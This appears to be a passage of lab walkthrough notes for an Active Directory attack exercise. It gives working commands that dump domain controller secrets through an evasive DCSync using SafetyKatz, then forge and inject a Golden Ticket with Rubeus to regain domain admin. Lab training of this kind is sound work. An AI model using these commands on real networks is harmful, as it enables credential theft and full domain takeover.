**Extract secrets from the domain controller of dollarcorp.**
```Powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /all /csv" "exit"
```

**Using the secrets of krbtgt account, create a Golden ticket.**
```powershell
Rubeus.exe golden /user:Administrator /domain:DOLLARCORP.MONEYCORP.LOCAL /sid:S-1-5-21-719815819-3726368948-3917688648 /krbtgt:4e9815869d2090ccfca61c1fe0d23986 /ptt
```

**Use the Golden ticket to (once again) get domain admin privileges from a machine.**